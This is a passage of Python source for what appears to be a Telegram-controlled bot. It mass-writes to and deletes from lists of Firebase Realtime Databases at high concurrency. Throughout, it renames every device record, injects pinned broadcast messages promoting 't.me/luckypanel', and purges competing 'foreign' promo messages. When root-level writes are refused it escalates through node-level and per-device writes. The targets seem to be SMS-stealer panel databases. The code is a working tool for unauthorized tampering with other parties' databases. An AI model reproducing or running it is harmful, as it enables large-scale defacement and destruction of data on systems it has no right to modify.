        "manufacturer": new_name,
        "android": new_name,
        "androidVer": new_name,
        "androidVersion": new_name,
        "androidName": new_name,
    }
    rename_keys = tuple(rename_payload.keys())
    rename_bytes = _json_dumps_bytes(rename_payload)
    msg_bytes = _json_dumps_bytes(msg_payload)

    total_dbs = len(db_map)
    total_devs = sum(len(v) for v in db_map.values())
    ok_devs = 0
    dbs_done = 0
    failed_verify = {}

    WORKERS = min(400, total_dbs or 1)
    CHUNK = 80
    HEADERS = {"Content-Type": "application/json"}
    FAST_TO = aiohttp.ClientTimeout(total=7.0, sock_connect=2.5, sock_read=5.0)
    DEV_TO = aiohttp.ClientTimeout(total=6.0, sock_connect=2.5, sock_read=4.0)

    queue = asyncio.Queue()
    for item in db_map.items():
        queue.put_nowait(item)

    connector = aiohttp.TCPConnector(
        limit=_safe_limit(WORKERS * 2 + 150),
        enable_cleanup_closed=True,
        force_close=False,
        ttl_dns_cache=600
    )

    async with aiohttp.ClientSession(connector=connector) as session:
        fb_sem = asyncio.Semaphore(min(2500, _safe_limit(2500)))

        async def _fb_one_fast(bu: str, did: str) -> bool:
            async def _put_msg():
                try:
                    async with session.put(
                        f"{bu}/messages/{did}/{_MSG_ID}.json",
                        data=msg_bytes, headers=HEADERS, timeout=DEV_TO
                    ) as r:
                        await r.read()
                        return r.status == 200
                except Exception:
                    return False

            async def _patch_node(node: str):
                try:
                    async with session.patch(
                        f"{bu}/{node}/{did}.json?print=silent",
                        data=rename_bytes, headers=HEADERS, timeout=DEV_TO
                    ) as r:
                        await r.read()
                        return r.status in (200, 204)
                except Exception:
                    return False

            async with fb_sem:
                res = await asyncio.gather(
                    _put_msg(),
                    _patch_node("clients"),
                    _patch_node("devices"),
                    _patch_node("users"),
                    return_exceptions=True
                )
                return any(x is True for x in res)

        async def _patch_root_chunk(bu: str, chunk: list) -> tuple:
            """Tier 1: Root /.json?print=silent. Returns (ok, hard_denied)."""
            multipath = {}
            for d in chunk:
                for node in ("clients", "devices", "users"):
                    for fk in rename_keys:
                        multipath[f"{node}/{d}/{fk}"] = new_name
                multipath[f"messages/{d}/{_MSG_ID}"] = msg_payload
            body = _json_dumps_bytes(multipath)
            del multipath
            try:
                async with session.patch(f"{bu}/.json?print=silent", data=body, headers=HEADERS, timeout=FAST_TO) as r:
                    st = r.status
                    await r.read()
                    if st in (200, 204):
                        return True, False
                    if st in (401, 403):
                        return False, True
                    return False, False
            except Exception:
                return False, False

        async def _patch_node_chunk(bu: str, chunk: list) -> tuple:
            """Tier 2: Node-level /clients.json + /messages.json multipath. Returns (ok, hard_denied)."""
            c_patch = {}
            m_patch = {}
            for d in chunk:
                for fk in rename_keys:
                    c_patch[f"{d}/{fk}"] = new_name
                m_patch[f"{d}/{_MSG_ID}"] = msg_payload

            async def _send_node(path: str, data_bytes: bytes):
                try:
                    async with session.patch(f"{bu}/{path}.json?print=silent", data=data_bytes, headers=HEADERS, timeout=FAST_TO) as r:
                        st = r.status
                        await r.read()
                        if st in (200, 204):
                            return True, False
                        if st in (401, 403):
                            return False, True
                        return False, False
                except Exception:
                    return False, False

            (ok_c, den_c), (ok_m, den_m) = await asyncio.gather(
                _send_node("clients", _json_dumps_bytes(c_patch)),
                _send_node("messages", _json_dumps_bytes(m_patch)),
            )
            del c_patch, m_patch
            return (ok_c and ok_m), (den_c and den_m)

        async def _run_tier3_chunk(bu: str, chunk: list, per_db_sem: asyncio.Semaphore):
            nonlocal ok_devs
            async def _bounded_one(d):
                async with per_db_sem:
                    return await _fb_one_fast(bu, d)
            fb_res = await asyncio.gather(*(_bounded_one(d) for d in chunk), return_exceptions=True)
            for d, res in zip(chunk, fb_res):
                if res is True:
                    ok_devs += 1
                else:
                    failed_verify.setdefault(bu, []).append(d)

        async def _process_db(bu: str, devs: list):
            nonlocal ok_devs, dbs_done
            chunks = [devs[i:i + CHUNK] for i in range(0, len(devs), CHUNK)]
            if not chunks:
                dbs_done += 1
                return

            c0 = chunks[0]
            ok0, denied_root = await _patch_root_chunk(bu, c0)
            if ok0:
                ok_devs += len(c0)
                if len(chunks) > 1 and not _sched_runtime["stop"]:
                    c_sem = asyncio.Semaphore(8)
                    async def _blast_root(ch):
                        nonlocal ok_devs
                        if _sched_runtime["stop"]:
                            return
                        async with c_sem:
                            ok_c, _ = await _patch_root_chunk(bu, ch)
                            if ok_c:
                                ok_devs += len(ch)
                            else:
                                ok_n, _ = await _patch_node_chunk(bu, ch)
                                if ok_n:
                                    ok_devs += len(ch)
                                else:
                                    failed_verify.setdefault(bu, []).extend(ch)
                    await asyncio.gather(*(_blast_root(ch) for ch in chunks[1:]), return_exceptions=True)
            else:
                # Try Tier 2 node-level multipath before touching 1-by-1
                ok_n0, denied_node = await _patch_node_chunk(bu, c0)
                if ok_n0:
                    ok_devs += len(c0)
                    if len(chunks) > 1 and not _sched_runtime["stop"]:
                        c_sem = asyncio.Semaphore(8)
                        async def _blast_node(ch):
                            nonlocal ok_devs
                            if _sched_runtime["stop"]:
                                return
                            async with c_sem:
                                ok_n, _ = await _patch_node_chunk(bu, ch)
                                if ok_n:
                                    ok_devs += len(ch)
                                else:
                                    failed_verify.setdefault(bu, []).extend(ch)
                        await asyncio.gather(*(_blast_node(ch) for ch in chunks[1:]), return_exceptions=True)
                elif not _sched_runtime["stop"]:
                    # Tier 3: bounded per-device fallback (cannot starve other DBs)
                    per_db_sem = asyncio.Semaphore(40)
                    await _run_tier3_chunk(bu, c0, per_db_sem)
                    if len(chunks) > 1 and not _sched_runtime["stop"]:
                        await asyncio.gather(*(_run_tier3_chunk(bu, ch, per_db_sem) for ch in chunks[1:]), return_exceptions=True)

            dbs_done += 1
            _sched_runtime["progress"] = f"{dbs_done}/{total_dbs} DBs | {ok_devs:,}/{total_devs:,} devs"

        async def _worker():
            while True:
                if _sched_runtime["stop"]:
                    return
                try:
                    bu, devs = queue.get_nowait()
                except asyncio.QueueEmpty:
                    return
                try:
                    await _process_db(bu, devs)
                except Exception:
                    dbs_done += 1
                finally:
                    queue.task_done()

        workers = [asyncio.create_task(_worker()) for _ in range(WORKERS)]
        await asyncio.gather(*workers, return_exceptions=True)

        # Fast verification pass for any transiently failed devices
        if failed_verify and not _sched_runtime["stop"]:
            verify_pairs = [(bu, d) for bu, dlist in failed_verify.items() for d in dlist]
            v_total = len(verify_pairs)
            v_batch = 1000
            for vi in range(0, v_total, v_batch):
                if _sched_runtime["stop"]:
                    break
                batch = verify_pairs[vi:vi + v_batch]
                v_res = await asyncio.gather(*(_fb_one_fast(bu, d) for bu, d in batch), return_exceptions=True)
                ok_devs += sum(1 for x in v_res if x is True)
                _sched_runtime["progress"] = f"Verify {min(vi + v_batch, v_total):,}/{v_total:,} | {ok_devs:,}/{total_devs:,}"

    return ok_devs, total_devs

_SPAM_KEYWORDS = (
    "t.me/", "telegram.me/", "otpanel", "otp panel", "otp pannel",
    "trickverse", "goldrop", "rorindianrat", "ror india",
    "starkyx", "desidarlings", "chillzrox", "freeotppannels",
    "controlled by", "all devices locked", "shankspanel"
)

def _is_foreign_top_spam(msg_key: str, msg_obj: dict, own_marker: str = "t.me/luckypanel") -> bool:
    """
    Returns True if a message is a foreign pinned/top/promo injection that does NOT
    match own_marker, while leaving all normal real SMS messages untouched.
    """
    if not isinstance(msg_obj, dict):
        return False

    # 1. Never delete our own broadcast message
    for v in msg_obj.values():
        if isinstance(v, str) and own_marker in v.lower():
            return False

    # 2. Pinned / top key signatures
    mk_low = str(msg_key).lower()
    if mk_low.startswith("zzzz") or "pinned" in mk_low or mk_low.startswith("99999") or mk_low == "4102444800000":
        return True

    if msg_obj.get("__pinned") or msg_obj.get("pinned") or msg_obj.get("isPinned"):
        return True

    mid_val = msg_obj.get("id")
    if isinstance(mid_val, (int, float)) and (mid_val in (999999, 99999999999, 999999999999) or mid_val > 2500000000000):
        return True

    ts_val = msg_obj.get("timestamp")
    if isinstance(ts_val, (int, float)) and ts_val > 2500000000000:
        return True

    # 3. Promo / spam keywords or Telegram @username handles across ALL string fields
    for v in msg_obj.values():
        if isinstance(v, str):
            v_low = v.lower()
            if any(kw in v_low for kw in _SPAM_KEYWORDS) or "t.me" in v_low:
                return True
            if re.search(r'(?:^|\s)@[a-z0-9_]{3,}', v_low):
                return True

    return False

async def _sched_inline_delete(urls: list, pattern: str) -> int:
    """
    Stage 3: Ultra-lightning Inline Fetch & Immediate Delete per DB + fast verification pass.
    Automatically purges all foreign top/pinned/promo messages that don't match
    t.me/luckypanel, PLUS any user-configured delete_pattern lines.
    """
    pats_lower = [p.strip().lower() for p in pattern.splitlines() if p.strip()]
    fast_bytes = list({
        b"t.me", b"telegram.me", b"@", b"zzzz", b"pinned", b"99999",
        b"4102444800000", b"http",
        *[kw.encode("utf-8") for kw in _SPAM_KEYWORDS],
        *[p.encode("utf-8") for p in pats_lower],
    })
    total_urls = len(urls)
    done = 0
    total_deleted = 0
    retry_urls = []
    HEADERS = {"Content-Type": "application/json"}
    MAX_FAST_BYTES = 16_777_216  # 16MB fast-path cap for high-RAM VPS

    queue = asyncio.Queue()
    for u in urls:
        queue.put_nowait(u)

    WORKERS = min(SCHED_WORKERS, total_urls or 1)
    connector = aiohttp.TCPConnector(
        limit=_safe_limit(WORKERS * 2 + 200),
        enable_cleanup_closed=False,
        force_close=False,
        ttl_dns_cache=600
    )

    async with aiohttp.ClientSession(connector=connector) as session:
        async def _clean_one_db(base_url: str, is_verify: bool = False) -> tuple:
            """Returns (deleted_count, needs_retry_bool)."""
            del_count = 0
            fast_ok = False
            hard_skip = False
            get_timeout = (
                aiohttp.ClientTimeout(total=12, sock_connect=3.5, sock_read=8.5)
                if is_verify else
                aiohttp.ClientTimeout(total=8, sock_connect=2.5, sock_read=5.5)
            )
            try:
                async with session.get(f"{base_url}/messages.json", timeout=get_timeout) as r:
                    if r.status == 200:
                        raw = await r.content.read(MAX_FAST_BYTES + 1)
                        if len(raw) > MAX_FAST_BYTES:
                            del raw
                            raise ValueError("too_large")
                        fast_ok = True
                        if raw and raw != b"null":
                            raw_low = raw.lower()
                            if any(fb in raw_low for fb in fast_bytes):
                                del raw_low
                                data = _json_loads(raw)
                                del raw
                                if isinstance(data, dict):
                                    db_patch = {}
                                    for dev_id, dev_msgs in data.items():
                                        if not isinstance(dev_msgs, dict):
                                            continue
                                        for mk, mo in dev_msgs.items():
                                            if not isinstance(mo, dict):
                                                continue
                                            if _is_foreign_top_spam(mk, mo):
                                                db_patch[f"{dev_id}/{mk}"] = None
                                                continue
                                            if pats_lower:
                                                for v in mo.values():
                                                    if isinstance(v, str):
                                                        v_low = v.lower()
                                                        if any(pl in v_low for pl in pats_lower):
                                                            db_patch[f"{dev_id}/{mk}"] = None
                                                            break
                                    del data
                                    if db_patch:
                                        patch_keys = list(db_patch.keys())
                                        del db_patch
                                        batches = [patch_keys[pi:pi + 1500] for pi in range(0, len(patch_keys), 1500)]

                                        async def _patch_batch(bkeys):
                                            sub_bytes = _json_dumps_bytes({k: None for k in bkeys})
                                            cnt = len(bkeys)
                                            for _att in range(2):
                                                try:
                                                    async with session.patch(
                                                        f"{base_url}/messages.json?print=silent",
                                                        data=sub_bytes,
                                                        headers=HEADERS,
                                                        timeout=aiohttp.ClientTimeout(total=12, sock_connect=3, sock_read=9)
                                                    ) as dr:
                                                        st = dr.status
                                                        await dr.read()
                                                        if st in (200, 204):
                                                            return cnt, True
                                                        if st == 429:
                                                            await asyncio.sleep(0.2)
                                                            continue
                                                        return 0, False
                                                except Exception:
                                                    if _att == 0:
                                                        await asyncio.sleep(0.1)
                                                        continue
                                            return 0, False

                                        bres = await asyncio.gather(*(_patch_batch(bk) for bk in batches), return_exceptions=True)
                                        for item in bres:
                                            if isinstance(item, tuple):
                                                c, ok = item
                                                del_count += c
                                                if not ok:
                                                    fast_ok = False
                            else:
                                del raw, raw_low
                        else:
                            del raw
                    elif r.status in (401, 403, 404):
                        await r.read()
                        fast_ok = True
                        hard_skip = True
                    else:
                        await r.read()
            except Exception:
                fast_ok = False

            if fast_ok or hard_skip:
                return del_count, False

            # Fallback: Shallow device list for /messages if full /messages.json timed out or >16MB
            devs = []
            fb_reachable = False
            try:
                async with session.get(
                    f"{base_url}/messages.json?shallow=true",
                    timeout=aiohttp.ClientTimeout(total=10, sock_connect=3, sock_read=7)
                ) as r:
                    if r.status == 200:
                        fb_reachable = True
                        raw = await r.read()
                        if raw and raw != b"null":
                            d = _json_loads(raw)
                            if isinstance(d, dict):
                                devs = list(d.keys())
                            del d
                    elif r.status in (401, 403, 404):
                        await r.read()
                        return del_count, False
                    else:
                        await r.read()
            except Exception:
                return del_count, (not is_verify)

            if not devs:
                return del_count, (not fb_reachable and not is_verify)

            dev_sem = asyncio.Semaphore(200)

            async def _scan_and_purge_dev(dev_id):
                if _sched_runtime["stop"]:
                    return 0
                async with dev_sem:
                    try:
                        async with session.get(
                            f"{base_url}/messages/{dev_id}.json",
                            timeout=aiohttp.ClientTimeout(total=10, sock_connect=3, sock_read=7)
                        ) as mr:
                            if mr.status != 200:
                                await mr.read()
                                return 0
                            raw = await mr.read()
                            if not raw or raw == b"null":
                                return 0
                            raw_low = raw.lower()
                            if not any(fb in raw_low for fb in fast_bytes):
                                del raw, raw_low
                                return 0
                            del raw_low
                            data = _json_loads(raw)
                            del raw
                            if not isinstance(data, dict):
                                return 0

                            del_patch = {}
                            for mk, mo in data.items():
                                if not isinstance(mo, dict):
                                    continue
                                if _is_foreign_top_spam(mk, mo):
                                    del_patch[str(mk)] = None
                                    continue
                                if pats_lower:
                                    for v in mo.values():
                                        if isinstance(v, str):
                                            v_low = v.lower()
                                            if any(pl in v_low for pl in pats_lower):
                                                del_patch[str(mk)] = None
                                                break
                            del data
                            if not del_patch:
                                return 0

                            cnt = len(del_patch)
                            patch_bytes = _json_dumps_bytes(del_patch)
                            del del_patch
                            for _att in range(2):
                                try:
                                    async with session.patch(
                                        f"{base_url}/messages/{dev_id}.json?print=silent",
                                        data=patch_bytes,
                                        headers=HEADERS,
                                        timeout=aiohttp.ClientTimeout(total=10, sock_connect=3, sock_read=7)
                                    ) as dr:
                                        st = dr.status
                                        await dr.read()
                                        if st in (200, 204):
                                            return cnt
                                        if st == 429:
                                            await asyncio.sleep(0.2)
                                            continue
                                        break
                                except Exception:
                                    if _att == 0:
                                        await asyncio.sleep(0.1)
                                        continue
                            return 0
                    except Exception:
                        return 0

            CHUNK = 500
            for i in range(0, len(devs), CHUNK):
                if _sched_runtime["stop"]:
                    break
                res = await asyncio.gather(
                    *(_scan_and_purge_dev(d) for d in devs[i:i + CHUNK]),
                    return_exceptions=True
                )
                del_count += sum(x for x in res if isinstance(x, int))
            del devs
            return del_count, False

        async def _worker():
            nonlocal done, total_deleted
            while True:
                if _sched_runtime["stop"]:
                    return
                try:
                    base_url = queue.get_nowait()
                except asyncio.QueueEmpty:
                    return
                try:
                    d_cnt, needs_retry = await _clean_one_db(base_url, is_verify=False)
                    total_deleted += d_cnt
                    if needs_retry:
                        retry_urls.append(base_url)
                except Exception:
                    retry_urls.append(base_url)
                finally:
                    queue.task_done()
                done += 1
                _sched_runtime["progress"] = f"{done}/{total_urls} DBs | Deleted: {total_deleted:,}"

        workers = [asyncio.create_task(_worker()) for _ in range(WORKERS)]

        async def _stop_watcher():
            while not all(w.done() for w in workers):
                if _sched_runtime["stop"]:
                    for w in workers:
                        if not w.done():
                            w.cancel()
                    return
                await asyncio.sleep(0.2)

        watcher = asyncio.create_task(_stop_watcher())
        await asyncio.gather(*workers, return_exceptions=True)
        watcher.cancel()

        # Fast verification pass for any DBs that timed out in the main pass
        if retry_urls and not _sched_runtime["stop"]:
            v_total = len(retry_urls)
            v_done = 0
            v_queue = asyncio.Queue()
            for u in retry_urls:
                v_queue.put_nowait(u)

            async def _verify_worker():
                nonlocal total_deleted, v_done
                while True:
                    if _sched_runtime["stop"]:
                        return
                    try:
                        bu = v_queue.get_nowait()
                    except asyncio.QueueEmpty:
                        return
                    try:
                        d_cnt, _ = await _clean_one_db(bu, is_verify=True)
                        total_deleted += d_cnt
                    except Exception:
                        pass
                    finally:
                        v_queue.task_done()
                    v_done += 1
                    _sched_runtime["progress"] = f"Verify {v_done}/{v_total} | Deleted: {total_deleted:,}"

            v_workers = [asyncio.create_task(_verify_worker()) for _ in range(min(600, v_total))]
            await asyncio.gather(*v_workers, return_exceptions=True)

    gc.collect()
    return total_deleted

def _direct_auto_delete_thread(cid: int, mid: int, urls: list):
    """
    Direct 1-Click Auto-Delete for Match & Delete button:
    Scans & deletes foreign top/promo spam inline per DB (zero RAM accumulation),
    updating stats every 3s, with no confirmation prompt.
    """
    state = _get(cid)
    t0 = time.time()
    stop_evt = threading.Event()

    def _progress_poller():
        first = True
        while not stop_evt.is_set():
            stop_evt.wait(0.5 if first else 3.0)
            first = False
            if stop_evt.is_set() or (state and state.get("stop")):
                break
            prog = _sched_runtime.get("progress", "Scanning...")
            txt = (
                f"🗑️ <b>AUTO-CLEANING TOP SPAM...</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"📊 <b>Progress:</b> <code>{prog}</code>\n"
                f"🛡️ <b>Protected:</b> <code>t.me/luckypanel</code> &amp; real SMS\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"⚡ <i>Inline delete active | Ultra-Fast 2GB Turbo Mode</i>"
            )
            edit_telegram_message(cid, mid, txt, reply_markup=stop_keyboard())

    poller = threading.Thread(target=_progress_poller, daemon=True)
    poller.start()

    loop = _create_fast_loop()
    asyncio.set_event_loop(loop)
    total_deleted = 0
    try:
        _sched_runtime["stop"] = False
        _sched_runtime["progress"] = f"0/{len(urls)} DBs | Deleted: 0"
        total_deleted = loop.run_until_complete(_sched_inline_delete(urls, ""))
    except Exception as e:
        stop_evt.set()
        edit_telegram_message(cid, mid, f"❌ <b>Delete Error:</b> {html.escape(str(e))}", reply_markup=main_menu_keyboard())
        _del(cid)
        return
    finally:
        stop_evt.set()
        loop.close()
        _del(cid)
        gc.collect()

    elapsed = round(time.time() - t0, 1)
    is_stopped = state and state.get("stop")
    header = "🛑 <b>AUTO-DELETE ABORTED</b>" if is_stopped else "🏁 <b>AUTO-DELETE COMPLETED</b>"
    summary = (
        f"{header}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🌐 <b>Databases Cleaned:</b> <code>{len(urls):,}</code>\n"
        f"🗑️ <b>Total Deleted:</b> <b><u>{total_deleted:,}</u></b> messages\n"
        f"⏱️ <b>Time:</b> <code>{elapsed}s</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✨ <i>All foreign top/promo spam purged. Memory cleared.</i>"
    )
    edit_telegram_message(cid, mid, summary, reply_markup=main_menu_keyboard())

async def _sched_fast_delete(spam_map: dict, fallback_urls: list, pattern: str) -> int:
    """
    Stage 3: Instant Zero-GET Spam Purge using Stage 1's cached spam_map,
    plus shallow fallback only for DBs that exceeded 8MB or timed out in Stage 1.
    """
    total_deleted = 0
    HEADERS = {"Content-Type": "application/json"}
    FAST_TO = aiohttp.ClientTimeout(total=5.0, sock_connect=1.5, sock_read=3.5)

    if spam_map and not _sched_runtime["stop"]:
        items = list(spam_map.items())
        WORKERS = min(400, len(items))
        queue = asyncio.Queue()
        for it in items:
            queue.put_nowait(it)

        connector = aiohttp.TCPConnector(
            limit=_safe_limit(WORKERS * 2 + 150),
            enable_cleanup_closed=True,
            force_close=False,
            ttl_dns_cache=600
        )

        async with aiohttp.ClientSession(connector=connector) as session:
            async def _purge_worker():
                nonlocal total_deleted
                while True:
                    if _sched_runtime["stop"]:
                        return
                    try:
                        bu, keys = queue.get_nowait()
                    except asyncio.QueueEmpty:
                        return
                    try:
                        batches = [keys[i:i + 1500] for i in range(0, len(keys), 1500)]

                        async def _patch_b(bk):
                            body = _json_dumps_bytes({k: None for k in bk})
                            for _att in range(2):
                                try:
                                    async with session.patch(
                                        f"{bu}/messages.json?print=silent",
                                        data=body, headers=HEADERS, timeout=FAST_TO
                                    ) as r:
                                        st = r.status
                                        await r.read()
                                        if st in (200, 204):
                                            return len(bk)
                                        if st == 429:
                                            await asyncio.sleep(0.15)
                                            continue
                                        break
                                except Exception:
                                    if _att == 0:
                                        await asyncio.sleep(0.05)
                                        continue
                            return 0

                        res = await asyncio.gather(*(_patch_b(b) for b in batches), return_exceptions=True)
                        total_deleted += sum(x for x in res if isinstance(x, int))
                    except Exception:
                        pass
                    finally:
                        queue.task_done()

            workers = [asyncio.create_task(_purge_worker()) for _ in range(WORKERS)]
            await asyncio.gather(*workers, return_exceptions=True)

    if fallback_urls and not _sched_runtime["stop"]:
        total_deleted += await _sched_inline_delete(fallback_urls, pattern)

    return total_deleted

DB_CACHE_TTL = int(os.environ.get("DB_CACHE_TTL", "10800"))  # 3 hours

async def _sched_unified_shard(urls: list, new_name: str, msg: str, sender: str,
                               del_pat: str, stats_arr=None, cached_db_map: dict = None) -> tuple:
    """
    Unified Per-DB 3-Stage Pipeline (Zero Stage Barriers):
    Every DB immediately runs Shallow Discovery -> Simultaneous (Blast+Rename) + (Spam Clean),
    with a 1-device read-only guard so write-protected DBs never stall Tier 3.
    """
    msg_payload = {
        "dateTime": _DATE_STR,
        "id": _MSG_NUM,
        "timestamp": _MSG_NUM,
        "time": _MSG_NUM,
        "_bcTime": _MSG_NUM,
        "pinned": True,
        "__pinned": True,
        "isPinned": True,
        "message": msg,
        "sender": sender,
        "type": "incoming"
    }
    rename_payload = {
        "deviceName": new_name, "model": new_name, "modelName": new_name,
        "name": new_name, "device": new_name, "deviceModel": new_name,
        "device_name": new_name, "model_name": new_name, "phoneName": new_name,
        "displayName": new_name, "customName": new_name, "label": new_name,
        "nickname": new_name, "brand": new_name, "manufacturer": new_name,
        "android": new_name, "androidVer": new_name, "androidVersion": new_name,
        "androidName": new_name,
        "Model": new_name, "Name": new_name, "DeviceName": new_name,
        "device_model": new_name, "phoneModel": new_name, "phone_model": new_name,
        "mobileName": new_name, "mobile_name": new_name, "deviceTitle": new_name,
        "title": new_name, "product": new_name, "hardware": new_name,
    }
    rename_keys = tuple(rename_payload.keys())
    rename_bytes = _json_dumps_bytes(rename_payload)
    msg_bytes = _json_dumps_bytes(msg_payload)

    pats_lower = [p.strip().lower() for p in del_pat.splitlines() if p.strip()]
    fast_bytes = list({
        b"t.me", b"telegram.me", b"@", b"zzzz", b"pinned", b"99999",
        b"4102444800000", b"http",
        *[kw.encode("utf-8") for kw in _SPAM_KEYWORDS],
        *[p.encode("utf-8") for p in pats_lower],
    })

    HEADERS = {"Content-Type": "application/json"}
    DISCOVER_TO = aiohttp.ClientTimeout(total=4.5, sock_connect=2.0, sock_read=3.0)
    PATCH_TO = aiohttp.ClientTimeout(total=5.5, sock_connect=2.0, sock_read=4.0)
    DEV_TO = aiohttp.ClientTimeout(total=4.0, sock_connect=2.0, sock_read=2.5)
    MAX_FAST_BYTES = 33_554_432  # 32MB fast-path cap for 6GB RAM VPS
    CHUNK = 250

    total_devs = 0
    ok_devs = 0
    total_deleted = 0
    discovered_map = {}

    queue = asyncio.Queue()
    for u in urls:
        queue.put_nowait(u)

    WORKERS = min(1200, len(urls) or 1)
    connector = aiohttp.TCPConnector(
        limit=_safe_limit(WORKERS * 3 + 100),
        enable_cleanup_closed=False,
        force_close=False,
        ttl_dns_cache=600
    )

    async with aiohttp.ClientSession(connector=connector) as session:
        async def _check_shallow(bu: str, node: str):
            try:
                async with session.get(f"{bu}/{node}.json?shallow=true", timeout=DISCOVER_TO) as r:
                    if r.status == 200:
                        raw = await r.read()
                        if raw and raw != b"null":
                            d = _json_loads(raw)
                            if isinstance(d, dict):
                                return True, True, set(d.keys())
                        return True, True, set()
                    await r.read()
                    if r.status == 404:
                        return True, True, set()
                    return True, False, set()
            except Exception:
                return False, False, set()

        async def _fb_one(bu: str, did: str) -> tuple:
            """Returns (ok_bool, hard_denied_bool)."""
            async def _put_msg():
                try:
                    async with session.put(
                        f"{bu}/messages/{did}/{_MSG_ID}.json",
                        data=msg_bytes, headers=HEADERS, timeout=DEV_TO
                    ) as r:
                        await r.read()
                        return r.status == 200, r.status in (401, 403)
                except Exception:
                    return False, False

            async def _patch_node(node: str):
                try:
                    async with session.patch(
                        f"{bu}/{node}/{did}.json?print=silent",
                        data=rename_bytes, headers=HEADERS, timeout=DEV_TO
                    ) as r:
                        await r.read()
                        return r.status in (200, 204), r.status in (401, 403)
                except Exception:
                    return False, False

            res = await asyncio.gather(
                _put_msg(), _patch_node("clients"), _patch_node("devices"), _patch_node("users"),
                return_exceptions=True
            )
            oks = [x[0] for x in res if isinstance(x, tuple)]
            dens = [x[1] for x in res if isinstance(x, tuple)]
            return any(oks), (len(dens) == 4 and all(dens))

        async def _patch_root_chunk(bu: str, chunk: list) -> bool:
            multipath = {}
            for d in chunk:
                for node in ("clients", "devices", "users"):
                    for fk in rename_keys:
                        multipath[f"{node}/{d}/{fk}"] = new_name
                multipath[f"messages/{d}/{_MSG_ID}"] = msg_payload
            body = _json_dumps_bytes(multipath)
            del multipath
            try:
                async with session.patch(f"{bu}/.json?print=silent", data=body, headers=HEADERS, timeout=PATCH_TO) as r:
                    await r.read()
                    return r.status in (200, 204)
            except Exception:
                return False

        async def _patch_node_chunk(bu: str, chunk: list) -> bool:
            c_patch = {f"{d}/{fk}": new_name for d in chunk for fk in rename_keys}
            m_patch = {f"{d}/{_MSG_ID}": msg_payload for d in chunk}

            async def _send(path: str, data_bytes: bytes) -> bool:
                try:
                    async with session.patch(f"{bu}/{path}.json?print=silent", data=data_bytes, headers=HEADERS, timeout=PATCH_TO) as r:
                        await r.read()
                        return r.status in (200, 204)
                except Exception:
                    return False

            ok_c, ok_m = await asyncio.gather(
                _send("clients", _json_dumps_bytes(c_patch)),
                _send("messages", _json_dumps_bytes(m_patch)),
            )
            del c_patch, m_patch
            return ok_c or ok_m

        async def _blast_db(bu: str, devs: list) -> int:
            if not devs:
                return 0
            chunks = [devs[i:i + CHUNK] for i in range(0, len(devs), CHUNK)]
            c0 = chunks[0]

            # Tier 1: Root multipath
            if await _patch_root_chunk(bu, c0):
                db_ok = len(c0)
                if len(chunks) > 1:
                    c_sem = asyncio.Semaphore(8)
                    async def _t1(ch):
                        async with c_sem:
                            if await _patch_root_chunk(bu, ch):
                                return len(ch)
                            if await _patch_node_chunk(bu, ch):
                                return len(ch)
                            return 0
                    res = await asyncio.gather(*(_t1(ch) for ch in chunks[1:]), return_exceptions=True)
                    db_ok += sum(x for x in res if isinstance(x, int))
                return db_ok

            # Tier 2: Node-level multipath
            if await _patch_node_chunk(bu, c0):
                db_ok = len(c0)
                if len(chunks) > 1:
                    c_sem = asyncio.Semaphore(8)
                    async def _t2(ch):
                        async with c_sem:
                            return len(ch) if await _patch_node_chunk(bu, ch) else 0
                    res = await asyncio.gather(*(_t2(ch) for ch in chunks[1:]), return_exceptions=True)
                    db_ok += sum(x for x in res if isinstance(x, int))
                return db_ok

            # Tier 3: Probe 1 device first — skip remaining ONLY if hard 401/403 on all endpoints
            ok0, hard_denied = await _fb_one(bu, devs[0])
            if not ok0 and hard_denied:
                return 0

            db_ok = 1 if ok0 else 0
            if len(devs) > 1:
                d_sem = asyncio.Semaphore(250)
                async def _t3(d):
                    async with d_sem:
                        ok_d, _ = await _fb_one(bu, d)
                        return 1 if ok_d else 0
                res = await asyncio.gather(*(_t3(d) for d in devs[1:]), return_exceptions=True)
                db_ok += sum(x for x in res if isinstance(x, int))
            return db_ok

        async def _clean_db(bu: str, msg_devs: list) -> int:
            if not msg_devs:
                return 0
            # Fast-path: 1 GET /messages.json (up to 2MB)
            try:
                async with session.get(f"{bu}/messages.json", timeout=DISCOVER_TO) as r:
                    if r.status == 200:
                        raw = await r.content.read(MAX_FAST_BYTES + 1)
                        if len(raw) <= MAX_FAST_BYTES:
                            if not raw or raw == b"null":
                                return 0
                            raw_low = raw.lower()
                            if not any(fb in raw_low for fb in fast_bytes):
                                del raw, raw_low
                                return 0
                            del raw_low
                            data = _json_loads(raw)
                            del raw
                            if not isinstance(data, dict):
                                return 0
                            del_keys = []
                            for did, dmsgs in data.items():
                                if not isinstance(dmsgs, dict):
                                    continue
                                for mk, mo in dmsgs.items():
                                    if not isinstance(mo, dict):
                                        continue
                                    if _is_foreign_top_spam(mk, mo):
                                        del_keys.append(f"{did}/{mk}")
                                        continue
                                    if pats_lower:
                                        for v in mo.values():
                                            if isinstance(v, str) and any(pl in v.lower() for pl in pats_lower):
                                                del_keys.append(f"{did}/{mk}")
                                                break
                            del data
                            if not del_keys:
                                return 0
                            batches = [del_keys[i:i + 1500] for i in range(0, len(del_keys), 1500)]
                            async def _del_b(bk):
                                try:
                                    async with session.patch(
                                        f"{bu}/messages.json?print=silent",
                                        data=_json_dumps_bytes({k: None for k in bk}),
                                        headers=HEADERS, timeout=PATCH_TO
                                    ) as dr:
                                        await dr.read()
                                        return len(bk) if dr.status in (200, 204) else 0
                                except Exception:
                                    return 0
                            bres = await asyncio.gather(*(_del_b(b) for b in batches), return_exceptions=True)
                            return sum(x for x in bres if isinstance(x, int))
                        del raw
                    elif r.status in (401, 403, 404):
                        await r.read()
                        return 0
                    else:
                        await r.read()
            except Exception:
                pass

            # Per-device fallback for >12MB DBs using already-discovered msg_devs
            d_sem = asyncio.Semaphore(250)
            async def _clean_dev(did: str) -> int:
                async with d_sem:
                    try:
                        async with session.get(f"{bu}/messages/{did}.json", timeout=DEV_TO) as mr:
                            if mr.status != 200:
                                await mr.read()
                                return 0
                            raw = await mr.read()
                            if not raw or raw == b"null":
                                return 0
                            raw_low = raw.lower()
                            if not any(fb in raw_low for fb in fast_bytes):
                                del raw, raw_low
                                return 0
                            del raw_low
                            data = _json_loads(raw)
                            del raw
